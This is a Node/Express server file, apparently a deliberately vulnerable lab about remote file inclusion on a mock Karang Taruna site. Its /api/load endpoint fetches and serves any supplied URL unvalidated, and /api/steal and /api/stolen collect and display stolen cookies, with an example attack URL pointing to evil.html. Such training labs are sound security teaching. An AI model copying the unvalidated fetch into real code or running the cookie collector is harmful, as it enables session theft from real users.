import express from 'express'
import fetch from 'node-fetch'
import cors from 'cors'

const app = express()
app.use(cors())
app.use(express.json())

const stolenData = []

const announcements = [
  { id: 1, name: 'Rapat Bulanan Karang Taruna', size: '1.2 MB', type: 'Meeting' },
  { id: 2, name: 'Kegiatan Bakti Sosial 2025', size: '890 KB', type: 'Event' },
  { id: 3, name: 'Laporan Keuangan Q4', size: '2.1 MB', type: 'Report' },
  { id: 4, name: 'Pendaftaran Anggota Baru', size: '650 KB', type: 'Form' }
]

app.get('/api/files', (req, res) => {
  res.json(announcements)
})

// VULNERABLE ENDPOINT - RFI
app.get('/api/load', async (req, res) => {
  const url = req.query.url
  
  if (!url) {
    return res.status(400).send('Missing url parameter')
  }
  
  console.log('[VULNERABLE] Loading from:', url)
  
  try {
    const response = await fetch(url)
    const content = await response.text()
    
    console.log('[VULNERABLE] Content loaded (' + content.length + ' bytes)')
    
    res.setHeader('Content-Type', 'text/html')
    res.send(content)
    
  } catch (error) {
    console.error('[ERROR]', error.message)
    res.status(500).send('Error: ' + error.message)
  }
})

// Receive stolen data
app.post('/api/steal', (req, res) => {
  const data = req.body
  stolenData.push({ ...data, timestamp: new Date().toISOString() })
  
  console.log('\n[ATTACK] Data stolen!')
  console.log('Type:', data.type)
  console.log('Cookies:', data.cookies || 'None')
  console.log('URL:', data.url || 'Unknown')
  console.log('Time:', new Date().toLocaleString())
  console.log('')
  
  res.json({ success: true })
})

// View stolen data
app.get('/api/stolen', (req, res) => {
  res.json({ 
    total: stolenData.length,
    attacks: stolenData 
  })
})

app.get('/', (req, res) => {
  res.send(`
    <!DOCTYPE html>
    <html>
    <head>
      <title>Karang Taruna API</title>
      <style>
        body { font-family: Arial; max-width: 800px; margin: 50px auto; padding: 20px; }
        h1 { color: #2d3748; border-bottom: 3px solid #48bb78; padding-bottom: 10px; }
        .warning { background: #fed7d7; border: 2px solid #fc8181; padding: 15px; border-radius: 8px; margin: 20px 0; }
        code { background: #2d3748; color: #68d391; padding: 3px 8px; border-radius: 4px; }
      </style>
    </head>
    <body>
      <h1>Karang Taruna Sejahtera - API</h1>
      
      <div class="warning">
        <h3>WARNING: RFI VULNERABILITY</h3>
        <p>Endpoint <code>/api/load</code> tidak memvalidasi URL!</p>
      </div>
      
      <h3>Endpoints:</h3>
      <ul>
        <li><code>GET /api/files</code> - List pengumuman</li>
        <li><code>GET /api/load?url=...</code> - Load dari URL (VULNERABLE)</li>
        <li><code>POST /api/steal</code> - Receive stolen data</li>
        <li><code>GET /api/stolen</code> - View stolen data</li>
      </ul>
      
      <h3>Attack Example:</h3>
      <code>http://localhost:5173/?page=http://localhost:5000/evil.html</code>
      
      <h3>Statistics:</h3>
      <p>Total attacks: ${stolenData.length}</p>
    </body>
    </html>
  `)
})

const port = 4000
app.listen(port, () => {
  console.log('\nKARANG TARUNA API')
  console.log('Port:', port)
  console.log('WARNING: RFI VULNERABILITY ACTIVE')
  console.log('URL: http://localhost:' + port + '\n')
})